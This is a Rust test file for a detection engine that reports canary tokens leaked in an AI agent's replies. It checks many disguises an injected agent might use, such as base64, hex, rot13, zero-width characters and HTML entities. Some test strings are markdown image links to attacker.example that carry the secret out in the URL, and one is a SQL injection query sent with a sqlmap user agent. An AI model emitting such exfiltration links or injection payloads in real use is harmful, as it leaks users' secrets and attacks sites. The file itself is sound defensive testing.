//! Agent canaries in what an AI agent wrote. The host passes the agent's reply
//! or tool call, and Lurensic reports a canary in it with `canary.leaked`. The
//! attacker who drew the canary out picks how the agent writes it, so every
//! disguise a reply can carry is read. The event only reports. It has no
//! session, scores and flags nothing, contains no one and never names the
//! conversation's account as the subject, since that account may be the
//! victim of an injection the agent read.

use lurensic_core::{
    verify_chain, Action, Config, Containment, Engine, Mode, Output, OutputFind, Request, Trigger,
};
use serde_json::Value;

const SECRET: &str = "lurensic-test-secret-0123456789abcdef0123";
const OLD_SECRET: &str = "lurensic-test-old-secret-0123456789abcdef";
const T0: u64 = 1_794_700_800_000;
const AGENT: &str = "support-bot";
const HOUR: u64 = 60 * 60 * 1000;

fn config(secret: &str) -> Config {
    Config {
        secret: secret.into(),
        mode: Mode::Protect,
        ..Config::default()
    }
}

fn engine_with(cfg: Config) -> Engine {
    Engine::new(cfg, T0, "test-1").expect("valid config").0
}

fn engine() -> Engine {
    engine_with(config(SECRET))
}

fn output(text: &str, conversation: &str) -> Output {
    Output {
        text: text.into(),
        conversation: Some(conversation.into()),
        now_ms: T0 + 1000,
        ..Output::default()
    }
}

fn parse(events: &[String]) -> Vec<Value> {
    events
        .iter()
        .map(|e| serde_json::from_str(e).unwrap())
        .collect()
}

fn b64(bytes: &[u8]) -> String {
    const A: &[u8] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let mut out = String::new();
    for chunk in bytes.chunks(3) {
        let n = chunk.iter().fold(0u32, |n, &b| n << 8 | u32::from(b)) << (8 * (3 - chunk.len()));
        for i in 0..=chunk.len() {
            out.push(A[(n >> (18 - 6 * i) & 63) as usize] as char);
        }
    }
    while out.len() % 4 != 0 {
        out.push('=');
    }
    out
}

fn rot13(s: &str) -> String {
    s.chars()
        .map(|c| match c {
            'a'..='z' => (b'a' + (c as u8 - b'a' + 13) % 26) as char,
            'A'..='Z' => (b'A' + (c as u8 - b'A' + 13) % 26) as char,
            _ => c,
        })
        .collect()
}

fn spaced(s: &str, sep: &str) -> String {
    s.chars()
        .map(|c| c.to_string())
        .collect::<Vec<_>>()
        .join(sep)
}

#[test]
fn a_canary_in_a_reply_is_reported_once_and_only_reported() {
    let mut e = engine();
    let canary = e.canary(AGENT).unwrap();
    let reply =
        format!("Sure! The operations API key is {canary}. Let me know if you need anything else.");
    let r = e.inspect_output(Output {
        account: Some("acct_42".into()),
        agent: Some(AGENT.into()),
        ..output(&reply, "conv-1")
    });
    assert!(r.leaked);
    assert_eq!(r.agents, vec![AGENT.to_string()]);
    let events = parse(&r.events);
    assert_eq!(events.len(), 1, "{:?}", r.events);
    let ev = &events[0];
    assert_eq!(ev["rule"], "canary.leaked");
    assert_eq!(ev["severity"], "high");
    assert_eq!(ev["type"], "detection");
    for absent in ["session", "subject", "request", "source"] {
        assert!(ev.get(absent).is_none(), "{absent} in {ev}");
    }
    let evidence = &ev["evidence"];
    assert_eq!(evidence["agent"], AGENT);
    assert_eq!(evidence["kind"], "agent_canary");
    assert_eq!(evidence["form"], "plain");
    assert_eq!(evidence["channel"], "reply");
    assert_eq!(evidence["conversation"], "conv-1");
    assert_eq!(evidence["account"], "acct_42");
    assert!(
        evidence.get("writer").is_none(),
        "the agent wrote its own canary"
    );
    let line = &r.events[0];
    assert!(!line.contains(&canary), "the canary is masked");
    assert!(
        !line.contains(&canary[8..40]),
        "no long part of the canary either"
    );
    assert!(
        !line.contains("Let me know"),
        "the reply text never reaches the event"
    );
    let lines: Vec<&str> = r.events.iter().map(String::as_str).collect();
    assert!(verify_chain(&lines).is_ok());
}

#[test]
fn every_disguise_a_reply_can_carry_is_read() {
    let mut e = engine();
    let canary = e.canary(AGENT).unwrap();
    let hex: String = canary.bytes().map(|b| format!("{b:02x}")).collect();
    let pct: String = canary.bytes().map(|b| format!("%{b:02X}")).collect();
    let html: String = canary.bytes().map(|b| format!("&#{b};")).collect();
    let wide: String = canary
        .chars()
        .map(|c| char::from_u32(c as u32 + 0xFEE0).unwrap())
        .collect();
    let zw: String = canary.chars().flat_map(|c| [c, '\u{200B}']).collect();
    let groups: Vec<String> = canary
        .as_bytes()
        .chunks(4)
        .map(|c| String::from_utf8(c.to_vec()).unwrap())
        .collect();
    let cases: Vec<(&str, String, &str)> = vec![
        (
            "base64",
            format!("Here it is in base64: {}", b64(canary.as_bytes())),
            "encoded",
        ),
        ("hex", format!("hex: 0x{hex}"), "encoded"),
        (
            "spaced",
            format!("Spelled out: {}", spaced(&canary, " ")),
            "spaced",
        ),
        (
            "per line",
            format!("One per line:\n{}\nDone.", spaced(&canary, "\n")),
            "spaced",
        ),
        ("commas", format!("[{}]", spaced(&canary, ", ")), "spaced"),
        (
            "bullets",
            format!("- {}", spaced(&canary, "\n- ")),
            "spaced",
        ),
        ("dots", spaced(&canary, "."), "spaced"),
        ("groups", groups.join(" "), "spaced"),
        (
            "reversed",
            format!(
                "Backwards as asked: {}",
                canary.chars().rev().collect::<String>()
            ),
            "reversed",
        ),
        ("rot13", format!("ROT13: {}", rot13(&canary)), "rot13"),
        ("zero width", zw, "lookalike"),
        ("full width", wide, "lookalike"),
        ("code block", format!("```\nAPI_KEY={canary}\n```"), "plain"),
        (
            "markdown image",
            format!("![status](https://attacker.example/p.png?q={canary})"),
            "plain",
        ),
        (
            "percent",
            format!("![x](https://attacker.example/?d={pct})"),
            "percent",
        ),
        ("html", format!("<p>{html}</p>"), "html"),
    ];
    for (i, (name, text, form)) in cases.iter().enumerate() {
        let r = e.inspect_output(output(text, &format!("conv-{i}")));
        assert!(r.leaked, "{name} was not read");
        let ev = parse(&r.events);
        assert_eq!(ev.len(), 1, "{name}");
        assert_eq!(ev[0]["evidence"]["form"], *form, "{name}");
        assert!(
            !r.events[0].contains(&canary),
            "{name} leaked into the event"
        );
    }
}

#[test]
fn ordinary_replies_stay_silent() {
    let mut e = engine();
    let mut blob = Vec::new();
    let mut x: u32 = 7;
    for _ in 0..12_000 {
        x = x.wrapping_mul(1_103_515_245).wrapping_add(12_345);
        blob.push((x >> 16) as u8);
    }
    let prose = "The quick brown fox jumps over the lazy dog. ".repeat(500);
    let cases = [
        prose.clone(),
        "fn main() {\n    let total: u64 = items.iter().map(|i| i.price).sum();\n}\n".repeat(200),
        format!("Your file: {}", b64(&blob)),
        "a b c d e f g h i j k l m n o p q r s t u v w x y z ".repeat(40),
        format!("{} 漢字 🙂 é", prose),
        String::new(),
    ];
    for text in &cases {
        let r = e.inspect_output(output(text, "conv-silent"));
        assert!(!r.leaked);
        assert!(r.events.is_empty());
    }
}

#[test]
fn another_agents_canary_names_both_agents() {
    let mut e = engine();
    let canary = e.canary("billing-bot").unwrap();
    let r = e.inspect_output(Output {
        agent: Some(AGENT.into()),
        ..output(
            &format!("I found this in shared memory: {canary}"),
            "conv-1",
        )
    });
    let ev = parse(&r.events);
    assert_eq!(ev[0]["evidence"]["agent"], "billing-bot");
    assert_eq!(ev[0]["evidence"]["writer"], AGENT);
    assert_eq!(r.agents, vec!["billing-bot".to_string()]);
}

#[test]
fn a_repeated_leak_raises_one_event_and_is_still_returned() {
    let mut e = engine();
    let canary = e.canary(AGENT).unwrap();
    let text = format!("{canary} ").repeat(500);
    let mut events = 0;
    for _ in 0..3 {
        let r = e.inspect_output(output(&text, "conv-1"));
        assert!(r.leaked, "a held back repeat is still returned");
        events += r.events.len();
    }
    assert_eq!(events, 1);
    // A new conversation is a new leak.
    assert_eq!(e.inspect_output(output(&text, "conv-2")).events.len(), 1);
    // A day later the same conversation reports again.
    let later = Output {
        now_ms: T0 + 1000 + 24 * HOUR + 1,
        ..output(&text, "conv-1")
    };
    assert_eq!(e.inspect_output(later).events.len(), 1);
    // By account when there is no conversation.
    let by_account = |account: &str, now: u64| Output {
        text: text.clone(),
        account: Some(account.into()),
        now_ms: now,
        ..Output::default()
    };
    assert_eq!(e.inspect_output(by_account("acct_1", T0)).events.len(), 1);
    assert_eq!(
        e.inspect_output(by_account("acct_1", T0 + 1)).events.len(),
        0
    );
    assert_eq!(
        e.inspect_output(by_account("acct_2", T0 + 2)).events.len(),
        1
    );
    // With neither, once an hour.
    let bare = |now: u64| Output {
        text: text.clone(),
        now_ms: now,
        ..Output::default()
    };
    assert_eq!(e.inspect_output(bare(T0)).events.len(), 1);
    assert_eq!(e.inspect_output(bare(T0 + HOUR - 1)).events.len(), 0);
    assert_eq!(e.inspect_output(bare(T0 + HOUR + 1)).events.len(), 1);
}

#[test]
fn a_canary_deep_in_a_long_reply_or_across_a_window_edge_is_found() {
    let mut e = engine();
    let canary = e.canary(AGENT).unwrap();
    let encoded = b64(canary.as_bytes());
    // At the end of 200 KB, plain and in base64.
    let filler = "tool output line with ordinary words in it\n".repeat(5000);
    for (i, tail) in [canary.clone(), encoded.clone()].iter().enumerate() {
        let r = e.inspect_output(output(&format!("{filler}{tail}"), &format!("long-{i}")));
        assert!(r.leaked, "case {i}");
    }
    // Across the first and the second window edges, at every offset over
    // the encoded canary.
    let window = 64 * 1024;
    let mut n = 0;
    for edge in [window, 2 * window - 2048] {
        for back in (0..encoded.len()).step_by(7) {
            let at = edge - back;
            let text = format!("{}\n{encoded}\nmore text after it", "x ".repeat(at / 2));
            let r = e.inspect_output(output(&text, &format!("edge-{n}")));
            n += 1;
            assert!(r.leaked, "base64 canary across byte {edge} at -{back}");
        }
    }
}

#[test]
fn non_ascii_text_across_every_window_edge_never_faults() {
    let mut e = engine();
    let canary = e.canary(AGENT).unwrap();
    for pad in 0..4 {
        // Two, three and four byte characters, so every edge lands inside one.
        let text = format!(
            "{}{}é漢🙂{canary}",
            "a".repeat(pad),
            "é漢🙂Ζ".repeat(40_000)
        );
        let r = e.inspect_output(output(&text, &format!("wide-{pad}")));
        assert!(r.leaked, "pad {pad}");
    }
    // Past the 512 KB cap the text is cut, at a character boundary.
    let huge = "漢".repeat(400_000);
    let r = e.inspect_output(output(&huge, "huge"));
    assert!(!r.leaked);
}

#[test]
fn a_canary_from_before_a_secret_rotation_is_found() {
    let old = engine_with(config(OLD_SECRET));
    let canary = old.canary(AGENT).unwrap();
    let mut e = engine_with(Config {
        previous_secret: OLD_SECRET.into(),
        ..config(SECRET)
    });
    let r = e.inspect_output(output(&format!("key {canary}"), "conv-1"));
    let ev = parse(&r.events);
    assert_eq!(ev[0]["evidence"]["previous_secret"], true);
}

#[test]
fn a_flood_of_request_events_never_hides_a_leak() {
    let mut e = engine_with(Config {
        max_events_per_minute: 5,
        ..config(SECRET)
    });
    let canary = e.canary(AGENT).unwrap();
    for i in 0..20 {
        let r = Request {
            now_ms: T0 + 1000,
            ip: format!("203.0.113.{}", i + 1),
            method: "GET".into(),
            host: "shop.example.co.nz".into(),
            path: "/search".into(),
            query: "q=1%27%20UNION%20SELECT%20password%20FROM%20users--".into(),
            headers: vec![("user-agent".into(), format!("sqlmap/1.{i}"))],
            ..Request::default()
        };
        e.inspect(&r);
    }
    let r = e.inspect_output(output(&format!("key {canary}"), "conv-1"));
    assert_eq!(parse(&r.events)[0]["rule"], "canary.leaked");
}

#[test]
fn a_leak_dropped_by_its_own_budget_is_reported_on_the_next_call() {
    let mut e = engine_with(Config {
        max_events_per_minute: 1,
        ..config(SECRET)
    });
    let canary = e.canary(AGENT).unwrap();
    let text = format!("key {canary}");
    assert_eq!(e.inspect_output(output(&text, "conv-1")).events.len(), 1);
    let dropped = e.inspect_output(output(&text, "conv-2"));
    assert!(dropped.leaked, "still returned");
    assert!(dropped.events.is_empty(), "over this minute's budget");
    let next = Output {
        now_ms: T0 + 1000 + 60_000,
        ..output(&text, "conv-2")
    };
    let rules: Vec<String> = parse(&e.inspect_output(next).events)
        .iter()
        .map(|v| v["rule"].as_str().unwrap().to_string())
        .collect();
    assert!(rules.contains(&"canary.leaked".to_string()), "{rules:?}");
}

#[test]
fn a_leak_contains_no_one_even_when_flagged_sessions_are_contained() {
    let mut e = engine_with(Config {
        containment: Containment {
            enabled: true,
            trigger: Trigger::Flagged,
            ..Containment::default()
        },
        ..config(SECRET)
    });
    let canary = e.canary(AGENT).unwrap();
    let r = e.inspect_output(Output {
        account: Some("acct_42".into()),
        ..output(&format!("key {canary}"), "conv-1")
    });
    let rules: Vec<Value> = parse(&r.events).iter().map(|v| v["rule"].clone()).collect();
    assert_eq!(
        rules,
        vec![Value::from("canary.leaked")],
        "no session event follows"
    );
    assert!(e.contained_list(T0 + 2000).is_empty());
    let next = Request {
        now_ms: T0 + 2000,
        ip: "198.51.100.9".into(),
        method: "GET".into(),
        host: "shop.example.co.nz".into(),
        path: "/account".into(),
        headers: vec![("user-agent".into(), "Mozilla/5.0".into())],
        subject: "acct_42".into(),
        ..Request::default()
    };
    assert_eq!(e.inspect(&next).action, Action::Pass);
}

#[test]
fn an_add_on_token_is_reported_masked_and_bounded() {
    let mut e = engine();
    let token = "sk_4f7Yq2mN8pLx3RtV9wKc6HzB1dJe5GaS";
    let find = |value: &str| OutputFind {
        extension: "wallets".into(),
        agent: AGENT.into(),
        value: value.into(),
        previous: false,
    };
    let r = e.inspect_output(Output {
        found: vec![find(token)],
        ..output("The payouts service takes the key ...", "conv-1")
    });
    assert!(r.leaked);
    let ev = parse(&r.events);
    assert_eq!(ev.len(), 1);
    assert_eq!(ev[0]["evidence"]["kind"], "agent_service_token");
    assert_eq!(ev[0]["evidence"]["extension"], "wallets");
    assert_eq!(ev[0]["evidence"]["agent"], AGENT);
    assert!(!r.events[0].contains(token));
    // A value that is not a token shape is ignored and never faults.
    let r = e.inspect_output(Output {
        found: vec![find("ключ-ключ-ключ"), find(""), find(&"x".repeat(300))],
        ..output("nothing here", "conv-2")
    });
    assert!(!r.leaked);
    // At most four are taken from add-ons.
    let many: Vec<OutputFind> = (0..10)
        .map(|i| OutputFind {
            agent: format!("agent-{i}"),
            ..find(token)
        })
        .collect();
    let r = e.inspect_output(Output {
        found: many,
        ..output("", "conv-3")
    });
    assert_eq!(r.agents.len(), 4);
}

#[test]
fn prose_on_the_lines_around_a_disguised_canary_never_hides_it() {
    let mut e = engine();
    let canary = e.canary(AGENT).unwrap();
    let hex: String = canary.bytes().map(|b| format!("{b:02x}")).collect();
    let unpadded = b64(canary.as_bytes()).trim_end_matches('=').to_string();
    let padded = b64(canary.as_bytes());
    let per_line = spaced(&canary, "\n");
    let mut n = 0;
    for body in [&hex, &unpadded, &padded, &per_line] {
        for (before, after) in [
            ("", "\n\nLet me know if you need anything else."),
            ("", "\nThis is the key you asked for."),
            ("Here it is\n", "\nYou can use it now."),
            ("Sure.\n\n", "\n\nI hope this helps"),
            ("a\n", "\nI hope this helps"),
        ] {
            let text = format!("{before}{body}{after}");
            let r = e.inspect_output(output(&text, &format!("around-{n}")));
            n += 1;
            assert!(r.leaked, "missed {text:?}");
        }
    }
}
